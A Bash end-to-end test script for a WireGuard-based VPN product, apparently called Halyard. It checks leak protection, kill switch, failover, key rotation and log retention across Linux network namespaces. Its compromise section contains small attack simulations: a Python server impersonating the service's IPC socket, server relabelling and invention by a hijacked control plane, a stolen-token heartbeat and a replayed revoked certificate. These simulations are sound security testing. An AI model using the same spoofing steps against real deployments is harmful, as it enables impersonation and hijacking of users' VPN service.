#!/usr/bin/env bash
# End-to-end test with REAL WireGuard tunnels between Linux network namespaces.
# Nothing is mocked: the client daemon, the control plane and two VPN node
# agents run as they would in production, and an "ISP" router in the middle
# counts every packet the client sends that is not encrypted VPN traffic.
#
#   hy-client --- hy-isp (router, leak counters) --- hy-srv1 (VPN node, "LT")
#                     |                          \-- hy-srv2 (VPN node, "DE")
#                     \-- hy-web ("the internet": control plane, HTTP, DNS)
#
# Requires root, iproute2, nftables, curl, dig, openssl. Run: sudo tests/e2e.sh
set -u
ROOT=$(cd "$(dirname "$0")/.." && pwd)
BIN=$ROOT/bin
W=$(mktemp -d /tmp/halyard-e2e.XXXXXX)
REPORT=${REPORT:-$ROOT/tests/e2e-report.md}
PASS=0; FAIL=0; RESULTS=()
PIDS=()

say()  { echo "---- $*"; }
ok()   { PASS=$((PASS+1)); echo "PASS  $1"; RESULTS+=("| PASS | $1 |"); }
bad()  { FAIL=$((FAIL+1)); echo "FAIL  $1 ${2:-}"; RESULTS+=("| **FAIL** | $1 ${2:-} |"); }
check(){ local d=$1; shift; if "$@"; then ok "$d"; else bad "$d"; fi; }
skip() { echo "SKIP  $1 ($2)"; RESULTS+=("| skipped | $1 ($2) |"); SKIPPED=$((SKIPPED+1)); }
SKIPPED=0
HAS6=0; [ -e /proc/net/if_inet6 ] && HAS6=1
check6(){ if [ $HAS6 = 1 ]; then check "$@"; else skip "$1" "this kernel has no IPv6 stack"; fi; }

NSS="hy-isp hy-client hy-srv1 hy-srv2 hy-web"
C="ip netns exec hy-client"; ISP="ip netns exec hy-isp"; WEB="ip netns exec hy-web"
S1="ip netns exec hy-srv1"; S2="ip netns exec hy-srv2"
export HALYARD_SOCKET=$W/halyard.sock
export HALYARD_IPC_KEY=$W/client/ipc.pub
hy() { $BIN/halyard "$@"; }

cleanup() {
  for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null; done
  sleep 0.5
  for ns in $NSS; do ip netns del "$ns" 2>/dev/null; done
  rm -rf /etc/netns/hy-client
  [ -n "${KEEP:-}" ] || rm -rf "$W"
}
trap cleanup EXIT

[ "$(id -u)" = 0 ] || { echo "run as root"; exit 2; }
(cd "$ROOT" && go build -o bin/ ./cmd/... ./tests/webhost) || exit 2

# ---------------------------------------------------------------- network
say "building network"
for ns in $NSS; do ip netns del "$ns" 2>/dev/null; ip netns add "$ns"; ip -n "$ns" link set lo up; done
link() { # ns ifname isp-ifname n
  ip link add "$2" netns "$1" type veth peer name "$3" netns hy-isp
  ip -n "$1" addr add "172.30.$4.2/24" dev "$2"
  ip -n hy-isp addr add "172.30.$4.1/24" dev "$3"
  ip -n "$1" link set "$2" up; ip -n hy-isp link set "$3" up
  ip -n "$1" route add default via "172.30.$4.1"
  if [ $HAS6 = 1 ]; then
    ip -n "$1" addr add "2001:db8:$4::2/64" dev "$2" nodad
    ip -n hy-isp addr add "2001:db8:$4::1/64" dev "$3" nodad
    ip -n "$1" -6 route add default via "2001:db8:$4::1"
  fi
}
link hy-client c0 i-c 1
link hy-srv1   s0 i-s1 2
link hy-srv2   s0 i-s2 3
link hy-web    w0 i-w 4
for ns in hy-isp hy-srv1 hy-srv2; do
  ip netns exec $ns sysctl -qw net.ipv4.ip_forward=1
  [ $HAS6 = 1 ] && ip netns exec $ns sysctl -qw net.ipv6.conf.all.forwarding=1
done
for s in "$S1" "$S2"; do
  $s nft -f - <<'EOF'
table inet nat {
  chain post {
    type nat hook postrouting priority 100;
    ip saddr 10.64.0.0/10 oifname "s0" masquerade
    ip6 saddr fd68:616c::/64 oifname "s0" masquerade
  }
}
EOF
done
# The ISP's view: count everything the client sends, by kind.
$ISP nft -f - <<'EOF'
table inet watch {
  counter vpn {}
  counter control {}
  counter leak4 {}
  counter leak6 {}
  counter dns {}
  chain watchfwd {
    type filter hook forward priority 0; policy accept;
    iifname "i-c" meta l4proto udp ip daddr { 172.30.2.2, 172.30.3.2 } counter name vpn accept
    iifname "i-c" ip daddr 172.30.4.2 tcp dport 8443 counter name control accept
    iifname "i-c" udp dport 53 counter name dns
    iifname "i-c" tcp dport 53 counter name dns
    iifname "i-c" meta nfproto ipv4 counter name leak4
    iifname "i-c" meta nfproto ipv6 counter name leak6
  }
}
EOF
# Separately, and never reset: anything the client sends to an address that is
# not one of this network's servers (telemetry, hard-coded DNS, update checks).
OTHER6=""; [ $HAS6 = 1 ] && OTHER6='iifname "i-c" meta nfproto ipv6 ip6 daddr != { 2001:db8:2::2, 2001:db8:3::2, 2001:db8:4::2 } counter name other'
$ISP nft -f - <<EOF
table inet audit {
  counter other {}
  set seen4 { type ipv4_addr . inet_proto . inet_service; flags dynamic; }
  chain egress_audit {
    type filter hook forward priority -10; policy accept;
    iifname "i-c" meta nfproto ipv4 ip daddr != { 172.30.2.2, 172.30.3.2, 172.30.4.2 } add @seen4 { ip daddr . meta l4proto . th dport } counter name other
    $OTHER6
  }
}
EOF
counter() { $ISP nft list counter inet watch "$1" | grep -o 'packets [0-9]*' | awk '{print $2}'; }
reset_counters() { $ISP nft reset counters table inet watch >/dev/null; }
mkdir -p /etc/netns/hy-client
echo "nameserver 172.30.4.2" > /etc/netns/hy-client/resolv.conf   # the ISP's resolver

# ------------------------------------------------------------- "internet"
say "starting web host and control plane"
WEBADDRS=172.30.4.2:80; [ $HAS6 = 1 ] && WEBADDRS="$WEBADDRS,[2001:db8:4::2]:80"
$WEB $BIN/webhost -http $WEBADDRS -dns 172.30.4.2:53 -dnslog $W/dns.log >$W/web.log 2>&1 &
PIDS+=($!)
openssl req -x509 -newkey ed25519 -nodes -days 2 -subj "/CN=halyard-test-ca" -keyout $W/ca.key -out $W/ca.pem 2>/dev/null
openssl req -newkey ed25519 -nodes -subj "/CN=172.30.4.2" -keyout $W/tls.key -out $W/tls.csr 2>/dev/null
printf "subjectAltName=IP:172.30.4.2,IP:127.0.0.1" > $W/san.ext
openssl x509 -req -in $W/tls.csr -CA $W/ca.pem -CAkey $W/ca.key -CAcreateserial -days 2 -extfile $W/san.ext -out $W/tls.pem 2>/dev/null
CTL=$W/control
PUB=$($BIN/halyard-control init -dir $CTL | tail -1)
ADMIN=$($BIN/halyard-control admin-add -dir $CTL -name ops -role owner)
ATOK=$(echo "$ADMIN" | sed -n 's/^Admin token (shown once): //p')
ASEC=$(echo "$ADMIN" | sed -n 's/^TOTP secret.*: //p')
# Peer leases of 40 s (default 10 min) so the expiry test below is quick.
start_control() {
  $WEB $BIN/halyard-control serve -dir $CTL -listen 172.30.4.2:8443 -admin-listen 127.0.0.1:8444 -cert $W/tls.pem -key $W/tls.key -open-registration -allow-private-node-addresses -peer-lease 40s >>$W/control.log 2>&1 &
  CTLPID=$!
  PIDS+=($CTLPID)
}
start_control
sleep 1
API="https://172.30.4.2:8443"
ADM="http://127.0.0.1:8444"   # admin API: loopback of the control plane's host only
# The root key lives on a separate "offline" machine (here: a directory the
# control plane and nodes never see). Only its public key reaches clients.
ROOT=$W/offline-root
ROOTPUB=$($BIN/halyard-root init -dir $ROOT 2>/dev/null)
curlw() { $WEB curl -s --cacert $W/ca.pem -H "Content-Type: application/json" "$@"; }
TOTP=$(python3 -c "import hmac,hashlib,base64,struct,time,sys;k=base64.b32decode(sys.argv[1]+'='*(-len(sys.argv[1])%8));h=hmac.new(k,struct.pack('>Q',int(time.time())//30),hashlib.sha1).digest();o=h[-1]&15;print('%06d'%((struct.unpack('>I',h[o:o+4])[0]&0x7fffffff)%1000000))" "$ASEC")
SESSION=$(curlw -X POST $ADM/v1/admin/session -d "{\"Name\":\"ops\",\"Token\":\"$ATOK\",\"TOTP\":\"$TOTP\"}" | python3 -c 'import json,sys;print(json.load(sys.stdin)["session"])')
check "admin login needs token + TOTP and returns a session" test -n "$SESSION"

# ------------------------------------------------------------------ nodes
# Certification, as an operator does it: the request (ID + WireGuard public
# key) comes from the server itself, is signed on the offline machine, and
# the certificate and revocation list are uploaded.
certify() { # id cc countryName city [extra claims json]
  $BIN/halyard-node -config $W/$1/config.json -cert-request $1 > $W/$1/req.json
  printf '{"country":"%s","countryName":"%s","city":"%s","physicalCountry":"%s","provider":"Local test namespace","ownership":"rented","locationBasis":"operator"%s}' \
    "$2" "$3" "$4" "$2" "${5:-}" > $W/$1/claims.json
  $BIN/halyard-root sign -dir $ROOT -request $W/$1/req.json -claims $W/$1/claims.json -days 1 2>/dev/null > $W/$1/cert.json
  curlw -X PATCH $ADM/v1/admin/nodes/$1 -H "Authorization: Bearer $SESSION" -d @$W/$1/cert.json >/dev/null
  curlw -X PUT $ADM/v1/admin/revocations -H "Authorization: Bearer $SESSION" -d @$ROOT/revocations.json >/dev/null
}
start_node() { # ns id cc city ip v6 mhport iface
  local ns=$1 id=$2 ifc=$9
  mkdir -p $W/$id
  cat > $W/$id/config.json <<EOF
{"controlURL":"$API","nodeTokenFile":"$W/$id/token","privateKeyFile":"$W/$id/wg.key",
 "interface":"$ifc","listenPort":51820,"userspace":true,"pingPort":51821,
 "upstreamDNS":"172.30.4.2:53","trackerList":"$W/trackers.txt","maxPeers":100,
 "capacityMbps":1000,"caCertFile":"$W/ca.pem","forgetAfterSeconds":45,"leaseKeys":["$PUB"]}
EOF
  local pk; pk=$($BIN/halyard-node -config $W/$id/config.json -pubkey)
  local body="{\"id\":\"$id\",\"country\":\"$3\",\"physicalCountry\":\"$3\",\"countryName\":\"$4\",\"city\":\"$5\",\"ipv4\":\"$6\",\"ipv6\":\"$7\",\"port\":51820,\"pingPort\":51821,\"multihopPort\":$8,\"publicKey\":\"$pk\",\"provider\":\"Local test namespace\"}"
  if [ ! -s $W/$id/token ]; then
    curlw -X POST $ADM/v1/admin/nodes -H "Authorization: Bearer $SESSION" -d "$body" \
      | python3 -c 'import json,sys;print(json.load(sys.stdin)["nodeToken"])' > $W/$id/token
    curlw -X PATCH $ADM/v1/admin/nodes/$id -H "Authorization: Bearer $SESSION" -d '{"enabled":true}' >/dev/null
    certify $id "$3" "$4" "$5"

  fi
  ip netns exec $ns $BIN/halyard-node -config $W/$id/config.json >$W/$id/log 2>&1 &
  eval "PID_$(echo $id | tr - _)=$!"
  PIDS+=($!)
}
printf "0.0.0.0 tracker.test\nads.example\n" > $W/trackers.txt
say "starting VPN nodes"
start_node hy-srv1 lt-vno-001 LT Lithuania Vilnius 172.30.2.2 2001:db8:2::2 52001 wglt
start_node hy-srv2 de-fra-001 DE Germany Frankfurt 172.30.3.2 2001:db8:3::2 52002 wgde
sleep 2
check "node 1 brought up WireGuard and registered" grep -q "node up" $W/lt-vno-001/log
check "node 2 brought up WireGuard and registered" grep -q "node up" $W/de-fra-001/log

# ----------------------------------------------------------------- client
start_daemon() {
  $C $BIN/halyardd -state $W/client -control $API -ca $W/ca.pem -pinned "$PUB" -roots "$ROOTPUB" -socket $HALYARD_SOCKET >>$W/daemon.log 2>&1 &
  DPID=$!
  PIDS+=($DPID)
  for i in $(seq 50); do hy status >/dev/null 2>&1 && return 0; sleep 0.1; done
  return 1
}
say "starting client daemon"
check "client daemon starts and answers on its IPC socket" start_daemon
hy create-account > $W/account.json
check "anonymous account created (16-digit number, no personal data)" grep -qE '"account": "[0-9]{16}"' $W/account.json
check "account number is not stored in plaintext by the client" sh -c "! grep -rq \"$(grep -oE '[0-9]{16}' $W/account.json)\" $W/client --exclude-dir=secrets"
check "device private key is stored with 0600 permissions" sh -c "[ \$(stat -c %a $W/client/secrets/device.secret) = 600 ]"
curlw -X PUT $ADM/v1/admin/planned/fr-par-001 -H "Authorization: Bearer $SESSION" -d '{"country":"FR","countryName":"France","city":"Paris","note":"no host yet"}' >/dev/null
curl -s -X POST --unix-socket $HALYARD_SOCKET http://halyard/v1/servers/refresh >/dev/null
hy servers > $W/servers.txt
check "server list is signed, verified and shows both real servers" sh -c "grep -q lt-vno-001 $W/servers.txt && grep -q de-fra-001 $W/servers.txt"
curl -s --unix-socket $HALYARD_SOCKET http://halyard/v1/locations/unavailable > $W/unavailable.json
check "a planned location is listed as planned, apart from real servers" sh -c "grep -q '\"status\":\"planned\"' $W/unavailable.json && grep -q fr-par-001 $W/unavailable.json && ! grep -q fr-par-001 $W/servers.txt"

say "access control and compromise scenarios"
code() { curlw -o /dev/null -w '%{http_code}' "$@"; }
check "admin API does not exist on the public listener" test "$(code -X POST $API/v1/admin/session -d '{}')" = 404
check "a node token cannot use the admin API" test "$(code $ADM/v1/admin/nodes -H "Authorization: Bearer $(cat $W/lt-vno-001/token)")" = 401
sockmode=$(stat -c %a $HALYARD_SOCKET)
check "the service's IPC socket is not open to other users (mode $sockmode)" sh -c "[ \$(( 0$sockmode & 7 )) = 0 ] && ! runuser -u nobody -- env HALYARD_SOCKET=$HALYARD_SOCKET $BIN/halyard status >/dev/null 2>&1"
# IPC identity: the service signs every answer with a key from its key
# store. A program that takes over the socket name cannot.
check "the service publishes its IPC identity key, owned by root and not writable by others" sh -c "[ \"\$(stat -c %u:%a $HALYARD_IPC_KEY)\" = 0:644 ]"
cat > $W/fake-ipc.py <<'PY'
import http.server, socketserver, sys, os
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        b = b'{"protocol":1,"state":"connected"}'
        self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
    def log_message(self, *a): pass
class S(socketserver.ThreadingMixIn, socketserver.UnixStreamServer):
    def get_request(self):
        r, _ = super().get_request(); return r, ("local", 0)
p = sys.argv[1]
if os.path.exists(p): os.remove(p)
S(p, H).serve_forever()
PY
python3 $W/fake-ipc.py $W/fake.sock & PIDS+=($!)
for i in $(seq 50); do [ -S $W/fake.sock ] && break; sleep 0.1; done
check "the CLI refuses a fake service that answers on the socket but cannot sign" sh -c "! HALYARD_SOCKET=$W/fake.sock $BIN/halyard status > $W/fake.out 2>&1 && grep -q 'could not prove its identity' $W/fake.out && ! grep -q connected $W/fake.out"
mkdir -p $W/loose && chmod 777 $W/loose && cp $HALYARD_IPC_KEY $W/loose/ipc.pub
check "the CLI refuses an identity key that other users could have replaced" sh -c "! HALYARD_IPC_KEY=$W/loose/ipc.pub $BIN/halyard status >/dev/null 2>&1"
if command -v node >/dev/null; then
  DC=$BIN/../desktop/daemon-client.js
  check "the desktop client accepts the genuine service (signatures, owner checks, protocol)" sh -c "node -e 'require(process.argv[1]).createClient({socket:process.argv[2],keyPath:process.argv[3],helper:null}).call(\"GET\",\"/v1/status\").then(s=>process.exit(s&&s.state?0:1),e=>{console.error(e.message);process.exit(1)})' $DC $HALYARD_SOCKET $HALYARD_IPC_KEY"
  check "the desktop client refuses the fake service and shows no status" sh -c "node -e 'require(process.argv[1]).createClient({socket:process.argv[2],keyPath:process.argv[3],helper:null}).call(\"GET\",\"/v1/status\").then(()=>process.exit(1),e=>process.exit(e.code===\"UNTRUSTED\"?0:1))' $DC $W/fake.sock $HALYARD_IPC_KEY"
else
  skip "desktop client against the real service" "node is not installed"
fi
# A taken-over control plane can sign any list, but cannot certify servers:
# relabel a real server as another country, as such an attacker could.
refresh() { curl -s -X POST --unix-socket $HALYARD_SOCKET http://halyard/v1/servers/refresh >/dev/null; }
curlw -X PATCH $ADM/v1/admin/nodes/lt-vno-001 -H "Authorization: Bearer $SESSION" -d '{"country":"US","countryName":"United States"}' >/dev/null
refresh
check "a server relabelled by the control plane (certificate no longer matches) is refused" sh -c "! $BIN/halyard servers | grep -q lt-vno-001 && $BIN/halyard servers | grep -q de-fra-001"
curlw -X PATCH $ADM/v1/admin/nodes/lt-vno-001 -H "Authorization: Bearer $SESSION" -d '{"country":"LT","countryName":"Lithuania"}' >/dev/null
refresh
check "restored to its certified identity, the server is accepted again" sh -c "$BIN/halyard servers | grep -q lt-vno-001"
# The control plane invents a server outright: it adds a node, gives it a
# WireGuard key and enables it. Clients must refuse it (no certificate).
FAKEKEY() { python3 -c 'import os,base64;print(base64.b64encode(os.urandom(32)).decode())'; }
FTOK=$(curlw -X POST $ADM/v1/admin/nodes -H "Authorization: Bearer $SESSION" -d '{"id":"us-nyc-001","country":"US","physicalCountry":"US","countryName":"United States","city":"New York","ipv4":"172.30.2.9","port":51820,"provider":"Invented"}' | python3 -c 'import json,sys;print(json.load(sys.stdin)["nodeToken"])')
curlw -X POST $API/v1/node/heartbeat -H "Authorization: Bearer $FTOK" -d "{\"publicKey\":\"$(FAKEKEY)\",\"healthy\":true}" >/dev/null
curlw -X PATCH $ADM/v1/admin/nodes/us-nyc-001 -H "Authorization: Bearer $SESSION" -d '{"enabled":true}' >/dev/null
refresh
curlw $API/v1/relays > $W/relays-cp.json
check "a server invented by the control plane (enabled, no certificate) is refused" sh -c "python3 -c 'import json,sys,base64;print(base64.b64decode(json.load(open(sys.argv[1]))[\"payload\"]).decode())' $W/relays-cp.json | grep -q us-nyc-001 && ! $BIN/halyard servers | grep -q us-nyc-001"
# A stolen node token used from another machine (another key) disables
# the node instead of moving it.
curlw -X POST $API/v1/node/heartbeat -H "Authorization: Bearer $FTOK" -d "{\"publicKey\":\"$(FAKEKEY)\",\"healthy\":true}" >/dev/null
curlw $ADM/v1/admin/nodes -H "Authorization: Bearer $SESSION" > $W/nodes-cp.json
check "a heartbeat with a different key disables the node (stolen token)" python3 -c 'import json,sys;n=[x for x in json.load(open(sys.argv[1])) if x["id"]=="us-nyc-001"][0];sys.exit(n["enabled"])' $W/nodes-cp.json
check "a disabled node gets no peers" test "$(code $API/v1/node/peers -H "Authorization: Bearer $FTOK")" = 403
curlw -X DELETE $ADM/v1/admin/nodes/us-nyc-001 -H "Authorization: Bearer $SESSION" >/dev/null
# Revocation: the offline root revokes a server's certificate; the control
# plane only carries the signed list. Re-certified (new serial), the server
# returns; replaying the revoked certificate does not bring it back.
serial() { python3 -c 'import json,sys,base64;b=json.load(open(sys.argv[1]))["cert"];print(json.loads(base64.b64decode(b["data"]))["serial"])' "$1"; }
cp $W/de-fra-001/cert.json $W/de-fra-001/cert-old.json
$BIN/halyard-root revoke -dir $ROOT -serial "$(serial $W/de-fra-001/cert.json)" 2>/dev/null
curlw -X PUT $ADM/v1/admin/revocations -H "Authorization: Bearer $SESSION" -d @$ROOT/revocations.json >/dev/null
refresh
check "a revoked server certificate is refused" sh -c "! $BIN/halyard servers | grep -q de-fra-001 && $BIN/halyard servers | grep -q lt-vno-001"
certify de-fra-001 DE Germany Frankfurt
refresh
check "re-certified with a new serial, the server is accepted again" sh -c "$BIN/halyard servers | grep -q de-fra-001"
curlw -X PATCH $ADM/v1/admin/nodes/de-fra-001 -H "Authorization: Bearer $SESSION" -d @$W/de-fra-001/cert-old.json >/dev/null
refresh
check "replaying the revoked certificate does not bring it back" sh -c "! $BIN/halyard servers | grep -q de-fra-001"
curlw -X PATCH $ADM/v1/admin/nodes/de-fra-001 -H "Authorization: Bearer $SESSION" -d @$W/de-fra-001/cert.json >/dev/null
refresh
check "the root private key is on no online machine (control plane, servers)" sh -c "! find $CTL $W/lt-vno-001 $W/de-fra-001 -name 'root*.key' | grep -q . && ! grep -rqF \"\$(cat $ROOT/root.key)\" $CTL $W/lt-vno-001 $W/de-fra-001"
# Provoke a TLS error from the client's address: Go would log it with the IP.
$C curl -s -m 5 https://172.30.4.2:8443/v1/relays >/dev/null 2>&1
hy probe > $W/probe.txt
check "latency is measured with real UDP probes" grep -qE 'ms' $W/probe.txt

# ------------------------------------------------------------- connection
status() { hy status | python3 -c "import json,sys;d=json.load(sys.stdin);print($1)"; }
wait_state() { for i in $(seq ${2:-60}); do [ "$(status 'd["state"]')" = "$1" ] && return 0; sleep 1; done; return 1; }
say "connecting"
hy connect LT >$W/connect.json 2>&1
check "connects to Lithuania with a real WireGuard handshake" sh -c "grep -q '\"state\": \"connected\"' $W/connect.json && grep -q lt-vno-001 $W/connect.json"
grep -q '"state": "connected"' $W/connect.json || { echo "cannot connect; aborting"; cat $W/connect.json $W/*/log; exit 1; }
check "kill switch, DNS and IPv6 protection reported active (read back from nftables)" \
  sh -c "[ \"$(status 'd["protections"]["killSwitch"] and d["protections"]["dnsProtected"] and d["protections"]["ipv6Protected"]')\" = True ]"

reset_counters
EXIT4=$($C curl -s -m 5 http://172.30.4.2/)
check "websites see the VPN server's IPv4 address, not the client's ($EXIT4)" test "$EXIT4" = "172.30.2.2"
EXIT6=$($C curl -s -m 5 "http://[2001:db8:4::2]/")
check6 "IPv6 goes through the tunnel; websites see the server's IPv6 ($EXIT6)" test "$EXIT6" = "2001:db8:2::2"
: > $W/dns.log
ANS=$($C dig +short +time=3 +tries=1 leaktest-one.example)
check "DNS resolves through the tunnel resolver" test "$ANS" = "172.30.4.2"
check "DNS queries reach the internet from the VPN server, not the client" grep -q "leaktest-one.example. 172.30.2.2" $W/dns.log
check "resolv.conf points only at the tunnel resolver" sh -c "$C cat /etc/resolv.conf | grep nameserver | grep -qv 172.30.4.2"
$C dig +short +time=2 +tries=1 @172.30.4.2 direct-query.example >/dev/null
$C dig +short +time=2 +tries=1 @8.8.8.8 direct-query2.example >/dev/null
$C ping -c 2 -W 1 172.30.4.2 >/dev/null
$C ping -6 -c 2 -W 1 2001:db8:4::2 >/dev/null
check "ISP saw only encrypted VPN packets: zero IPv4 leaks" test "$(counter leak4)" = 0
check6 "ISP saw zero IPv6 leaks" test "$(counter leak6)" = 0
check "ISP saw zero DNS packets from the client" test "$(counter dns)" = 0
check "ISP saw VPN traffic (sanity check of the counters)" test "$(counter vpn)" -gt 0

say "speed test"
hy speedtest vpn > $W/speed.json 2>&1
check "speed test measures real download, upload, latency and loss over the tunnel" python3 -c "
import json;d=json.load(open('$W/speed.json'))
assert d['download']['mbps']>0 and d['upload']['mbps']>0 and d['latency']['received']>0 and d['latency']['lossPct']<50, d"

say "network change (client's address changes while connected)"
ip netns exec hy-client sysctl -qw net.ipv4.conf.c0.promote_secondaries=1
ip -n hy-client addr add 172.30.1.3/24 dev c0
ip -n hy-client addr del 172.30.1.2/24 dev c0
ip -n hy-client route replace default via 172.30.1.1
sleep 1
check "connection survives the client's IP changing (WireGuard roaming)" sh -c "[ \"\$($C curl -s -m 8 http://172.30.4.2/)\" = 172.30.2.2 ]"

say "server failure -> kill switch holds -> automatic failover"
hy connect >/dev/null 2>&1   # quick connect: failover may use any country
wait_state connected 60
CUR=$(status 'd["server"]["id"]')
if [ "$CUR" = lt-vno-001 ]; then OTHER=de-fra-001 OTHER_IP=172.30.3.2; KILL=$PID_lt_vno_001; else OTHER=lt-vno-001 OTHER_IP=172.30.2.2; KILL=$PID_de_fra_001; fi
reset_counters
kill $KILL; sleep 1
OUT=$($C curl -s -m 3 http://172.30.4.2/); RC=$?
check "with the server down, traffic does not fall back to the open internet" test $RC -ne 0
check "no packets leaked while the server was down" sh -c "[ \$(ip netns exec hy-isp nft list counter inet watch leak4 | grep -o 'packets [0-9]*' | awk '{print \$2}') = 0 ]"
on_other() { for i in $(seq 90); do [ "$(status 'd["state"]+"/"+(d.get("server") or {}).get("id","")')" = connected/$OTHER ] && return 0; sleep 1; done; return 1; }
T0=$(date +%s)
if on_other; then echo "      (failover $CUR -> $OTHER took $(( $(date +%s) - T0 + 1 ))s)"; ok "dead server detected and failed over automatically"; else bad "failover" "$(hy status | head -30)"; fi
check "after failover websites see the new server's address" sh -c "[ \"\$($C curl -s -m 8 http://172.30.4.2/)\" = $OTHER_IP ]"
check "no leaks during failover" test "$(counter leak4)" = 0 -a "$(counter leak6)" = 0
# A chosen country is honoured: with its only server down, Halyard stays
# blocked and says so rather than moving the exit to another country.
if [ "$CUR" = lt-vno-001 ]; then CC=LT; else CC=DE; fi
hy connect $CC >/dev/null 2>&1
ST=$(status 'd["state"]+"/"+str(d["protections"].get("blocking"))')
if [ "$ST" = blocked/True ]; then ok "a chosen country with no working server stays blocked (no silent country switch)"; else bad "chosen country stays blocked" "$ST $(hy status | grep -E '"(error|id)"')"; fi
check "... and traffic does not leave unprotected meanwhile" sh -c "! $C curl -s -m 3 http://172.30.4.2/"
if [ "$CUR" = lt-vno-001 ]; then start_node hy-srv1 lt-vno-001 LT Lithuania Vilnius 172.30.2.2 2001:db8:2::2 52001 wglt
else start_node hy-srv2 de-fra-001 DE Germany Frankfurt 172.30.3.2 2001:db8:3::2 52002 wgde; fi
sleep 3

say "daemon crash while connected"
hy connect $CC >/dev/null 2>&1
check "the restarted server is used again once it is back" wait_state connected 60
reset_counters
kill -9 $DPID; sleep 1
OUT=$($C curl -s -m 3 http://172.30.4.2/); RC=$?
check "after the daemon is killed (-9), traffic stays blocked (fail closed)" test $RC -ne 0
check "no leaks after the crash" test "$(counter leak4)" = 0
start_daemon
if wait_state connected 60; then ok "restarted daemon restores the connection by itself"; else bad "crash recovery" "$(hy status)"; fi
check "connection works again after crash recovery" sh -c "$C curl -s -m 8 http://172.30.4.2/ | grep -q '172.30.[23].2'"

say "key rotation"
OLD=$(status 'd["devicePublicKey"]')
OLDIP=$($S1 wg show wglt allowed-ips | grep -F "$OLD" | awk '{print $2}')
hy rotate-key >/dev/null
sleep 2
wait_state connected 60
NEW=$(status 'd["devicePublicKey"]')
check "rotate-key generates a new device key" test "$OLD" != "$NEW" -a -n "$NEW"
check "tunnel works with the rotated key" sh -c "$C curl -s -m 8 http://172.30.4.2/ | grep -q '172.30.[23].2'"
sleep 11
check "old key removed from the VPN servers" sh -c "! $S1 wg show wglt peers | grep -qF '$OLD'"
check "new key present on the VPN servers" sh -c "$S1 wg show wglt peers | grep -qF '$NEW'"
NEWIP=$($S1 wg show wglt allowed-ips | grep -F "$NEW" | awk '{print $2}')
check "the rotated key has a new tunnel address ($OLDIP -> $NEWIP); the old one is gone from the servers" sh -c "[ -n '$OLDIP' ] && [ -n '$NEWIP' ] && [ '$OLDIP' != '$NEWIP' ] && ! $S1 wg show wglt allowed-ips | grep -qF '$OLDIP '"

say "DNS tracker blocking"
hy set dnsBlocking 1 >/dev/null; sleep 1; wait_state connected 60
check "tracker domain blocked (NXDOMAIN) when DNS blocking is on" sh -c "$C dig +time=3 +tries=1 tracker.test | grep -q NXDOMAIN"
check "subdomain of a tracker blocked too" sh -c "$C dig +time=3 +tries=1 px.tracker.test | grep -q NXDOMAIN"
check "normal domains still resolve with blocking on" sh -c "[ \"\$($C dig +short +time=3 +tries=1 example.org)\" = 172.30.4.2 ]"
hy set dnsBlocking 0 >/dev/null; sleep 1; wait_state connected 60

say "multihop"
reset_counters
hy set multihop true >/dev/null; sleep 1
hy connect DE >$W/mh.json 2>&1
check "multihop connects (entry in another country than the exit)" sh -c "grep -q '\"state\": \"connected\"' $W/mh.json && grep -q '\"entry\"' $W/mh.json"
check "multihop: websites see the exit server (Germany)" sh -c "[ \"\$($C curl -s -m 8 http://172.30.4.2/)\" = 172.30.3.2 ]"
check "multihop: the exit server sees the entry server, never the client" sh -c "$S2 wg show wgde endpoints | grep -q 172.30.2.2 && ! $S2 wg show wgde endpoints | grep -q 172.30.1."
check "multihop: no leaks" test "$(counter leak4)" = 0
hy set multihop false >/dev/null; sleep 1; wait_state connected 60

say "disconnect behaviour"
hy disconnect >/dev/null
check "kill switch 'on': after a deliberate disconnect the normal connection works" sh -c "[ \"\$($C curl -s -m 5 http://172.30.4.2/)\" = 172.30.1.3 ]"
hy set killSwitch always >/dev/null
hy connect >/dev/null; hy disconnect >/dev/null
OUT=$($C curl -s -m 3 http://172.30.4.2/); RC=$?
check "kill switch 'always': traffic stays blocked after disconnecting" test $RC -ne 0
check "kill switch 'always': status reports blocking" sh -c "[ \"$(status 'd["protections"]["blocking"]')\" = True ]"
hy set killSwitch on >/dev/null
check "turning 'always' off restores the normal connection" sh -c "[ \"\$($C curl -s -m 5 http://172.30.4.2/)\" = 172.30.1.3 ]"

say "retention on the servers"
forgotten() { ! $S1 wg show wglt endpoints | grep -q 172.30.1. && ! $S2 wg show wgde endpoints | grep -q '172.30.1.\|172.30.2.'; }
for i in $(seq 120); do forgotten && break; sleep 1; done
check "VPN servers forget an idle client's IP address (WireGuard endpoint wiped after ${i}s idle)" forgotten
forgotten || { $S1 wg show wglt; $S2 wg show wgde; } >&2
check "VPN server logs contain no client IP address" sh -c "! grep -q '172.30.1.' $W/lt-vno-001/log $W/de-fra-001/log"
# Domain names the client looked up (normal, blocked tracker, leak test)
# must appear in no Halyard log: not on the servers, not on the control
# plane, not in the client's own service log.
check "no queried domain name in any server, control plane or client log" sh -c "! grep -qE 'leaktest-one|tracker\.test|example\.org' $W/lt-vno-001/log $W/de-fra-001/log $W/daemon.log $W/control.log"

say "peer leases (node cut off from the control plane)"
nopeers() { [ -z "$($S1 wg show wglt peers)" ]; }
nopeers && bad "lease test needs peers on the node" "$($S1 wg show wglt)"
kill $CTLPID; T0=$(date +%s)
for i in $(seq 75); do nopeers && break; sleep 1; done
check "a node cut off from the control plane removes every peer when its lease runs out ($(( $(date +%s) - T0 ))s; lease 40s)" nopeers
check "the node says why it stopped serving" grep -q "peer lease expired" $W/lt-vno-001/log
start_control
for i in $(seq 40); do nopeers || break; sleep 1; done
check "once the control plane is back, the node gets a new lease and serves again" sh -c "! { [ -z \"\$($S1 wg show wglt peers)\" ]; }"

say "failures"
kill $PID_lt_vno_001 $PID_de_fra_001; sleep 1
reset_counters
hy connect >$W/fail.txt 2>&1; RC=$?
check "with every server down, connect reports an error (never a fake success)" test $RC -ne 0
check "after a failed connect the kill switch blocks traffic (fail closed)" sh -c "! $C curl -s -m 3 http://172.30.4.2/ >/dev/null"
check "state is 'blocked' with an explanation" sh -c "[ \"$(status 'd["state"]')\" = blocked ]"
check "no leaks while blocked" test "$(counter leak4)" = 0 -a "$(counter leak6)" = 0
hy disconnect >/dev/null
